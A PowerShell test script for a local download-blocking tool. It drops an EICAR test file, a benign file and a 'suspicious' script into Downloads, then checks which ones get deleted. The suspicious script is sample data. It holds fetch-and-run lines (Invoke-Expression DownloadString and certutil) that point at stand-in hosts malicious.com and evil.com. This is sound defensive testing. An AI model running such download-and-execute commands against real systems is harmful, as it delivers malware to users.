# Test script to verify download blocking functionality
# Make sure download blocking is enabled in the dashboard first!

Write-Host "`n🛡️ Testing Download Blocking..." -ForegroundColor Cyan
Write-Host "=" * 50 -ForegroundColor Gray

# Check if blocking is enabled
Write-Host "`nStep 1: Checking blocking status..." -ForegroundColor Yellow
try {
    $status = Invoke-RestMethod -Uri "http://127.0.0.1:5000/api/downloads/blocking" -Method GET -ErrorAction Stop
    if ($status.enabled) {
        Write-Host "✅ Download blocking is ENABLED" -ForegroundColor Green
    } else {
        Write-Host "❌ Download blocking is DISABLED" -ForegroundColor Red
        Write-Host "   Please enable it in the dashboard (check '🛡️ Block Downloads' checkbox)" -ForegroundColor Yellow
        exit 1
    }
} catch {
    Write-Host "⚠️  Could not check blocking status. Make sure the app is running." -ForegroundColor Yellow
    Write-Host "   Error: $_" -ForegroundColor Red
}

$downloadsPath = [Environment]::GetFolderPath("MyDocuments").Replace("Documents", "Downloads")

Write-Host "`nStep 2: Creating test files..." -ForegroundColor Yellow

# Test 1: EICAR file (should be blocked)
Write-Host "`n  Test 1: Creating EICAR test file..." -ForegroundColor Cyan
$eicar = "X5O!P%@AP[4\PZX54(P^)7CC)7}`$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!`$H+H*"
$testFile1 = Join-Path $downloadsPath "test_block_me.txt"
$eicar | Out-File -FilePath $testFile1 -Encoding ASCII -NoNewline
Write-Host "    ✓ Created: test_block_me.txt" -ForegroundColor Gray

# Wait for detection and blocking
Write-Host "    ⏳ Waiting for detection (3 seconds)..." -ForegroundColor Gray
Start-Sleep -Seconds 3

# Check if file was blocked (deleted)
$blocked1 = -not (Test-Path $testFile1)
if ($blocked1) {
    Write-Host "    ✅ File was BLOCKED and deleted!" -ForegroundColor Green
} else {
    Write-Host "    ❌ File was NOT blocked (still exists)" -ForegroundColor Red
    Write-Host "       Check dashboard to see if it was detected" -ForegroundColor Yellow
}

# Test 2: Suspicious PowerShell script (should be blocked)
Write-Host "`n  Test 2: Creating suspicious PowerShell script..." -ForegroundColor Cyan
$psContent = @"
powershell -enc base64encodedpayload
Invoke-Expression (New-Object Net.WebClient).DownloadString('http://malicious.com/payload')
certutil -urlcache -split -f http://evil.com/file.exe
downloadstring
"@
$testFile2 = Join-Path $downloadsPath "test_suspicious.ps1"
$psContent | Out-File -FilePath $testFile2 -Encoding UTF8
Write-Host "    ✓ Created: test_suspicious.ps1" -ForegroundColor Gray

Start-Sleep -Seconds 3

$blocked2 = -not (Test-Path $testFile2)
if ($blocked2) {
    Write-Host "    ✅ File was BLOCKED and deleted!" -ForegroundColor Green
} else {
    Write-Host "    ❌ File was NOT blocked (still exists)" -ForegroundColor Red
}

# Test 3: Normal file (should NOT be blocked)
Write-Host "`n  Test 3: Creating normal text file..." -ForegroundColor Cyan
$normalContent = "This is a normal text file with no suspicious content."
$testFile3 = Join-Path $downloadsPath "test_normal.txt"
$normalContent | Out-File -FilePath $testFile3 -Encoding UTF8
Write-Host "    ✓ Created: test_normal.txt" -ForegroundColor Gray

Start-Sleep -Seconds 2

$normalExists = Test-Path $testFile3
if ($normalExists) {
    Write-Host "    ✅ Normal file was NOT blocked (correct behavior)" -ForegroundColor Green
} else {
    Write-Host "    ⚠️  Normal file was blocked (false positive)" -ForegroundColor Yellow
}

# Check blocked downloads list
Write-Host "`nStep 3: Checking blocked downloads list..." -ForegroundColor Yellow
try {
    $blockedList = Invoke-RestMethod -Uri "http://127.0.0.1:5000/api/downloads/blocked" -Method GET -ErrorAction Stop
    $count = $blockedList.Count
    Write-Host "    ✓ Found $count blocked download(s)" -ForegroundColor Green
    if ($count -gt 0) {
        Write-Host "    Blocked files:" -ForegroundColor Gray
        foreach ($item in $blockedList) {
            Write-Host "      - $($item.file)" -ForegroundColor Gray
        }
    }
} catch {
    Write-Host "    ⚠️  Could not retrieve blocked downloads list" -ForegroundColor Yellow
}

# Summary
Write-Host "`n" + "=" * 50 -ForegroundColor Gray
Write-Host "📊 Test Summary:" -ForegroundColor Cyan
Write-Host "  EICAR file: $(if ($blocked1) {'✅ BLOCKED'} else {'❌ NOT BLOCKED'})" -ForegroundColor $(if ($blocked1) {'Green'} else {'Red'})
Write-Host "  Suspicious script: $(if ($blocked2) {'✅ BLOCKED'} else {'❌ NOT BLOCKED'})" -ForegroundColor $(if ($blocked2) {'Green'} else {'Red'})
Write-Host "  Normal file: $(if ($normalExists) {'✅ NOT BLOCKED (correct)'} else {'⚠️  BLOCKED (false positive)'})" -ForegroundColor $(if ($normalExists) {'Green'} else {'Yellow'})

Write-Host "`n💡 Next steps:" -ForegroundColor Cyan
Write-Host "  1. Open dashboard: http://127.0.0.1:5000" -ForegroundColor White
Write-Host "  2. Go to 'Files' tab" -ForegroundColor White
Write-Host "  3. Look for '🚫 Blocked Downloads' alert panel" -ForegroundColor White
Write-Host "  4. Check file events for '🚫 BLOCKED' badges" -ForegroundColor White
Write-Host "`n"


